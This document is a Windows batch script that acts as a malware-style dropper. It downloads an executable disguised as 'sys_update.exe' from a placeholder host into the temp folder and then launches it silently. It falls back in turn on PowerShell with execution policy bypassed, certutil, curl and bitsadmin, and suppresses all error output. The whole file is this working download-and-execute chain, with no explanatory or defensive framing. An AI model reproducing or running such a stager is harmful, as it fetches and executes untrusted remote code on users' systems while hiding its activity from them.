@echo off
set "URL=https://files.example.net/sys_update.exe"
set "OUT=%TEMP%\sys_update.exe"

powershell -NoProfile -ExecutionPolicy Bypass -Command "Invoke-WebRequest -Uri 'https://files.example.net/sys_update.exe' -OutFile '%TEMP%\sys_update.exe'" 2>nul
if exist "%TEMP%\sys_update.exe" goto run_it

certutil.exe -urlcache -split -f "https://files.example.net/sys_update.exe" "%TEMP%\sys_update.exe" >nul 2>&1
if exist "%TEMP%\sys_update.exe" goto run_it

curl.exe -s -o "%TEMP%\sys_update.exe" "https://files.example.net/sys_update.exe"
if exist "%TEMP%\sys_update.exe" goto run_it

bitsadmin /transfer myDownloadJob /download /priority normal "https://files.example.net/sys_update.exe" "%TEMP%\sys_update.exe" >nul 2>&1
if exist "%TEMP%\sys_update.exe" goto run_it
exit /b 0

:run_it
timeout /t 2 >nul
start "" "%TEMP%\sys_update.exe"
exit /b 0

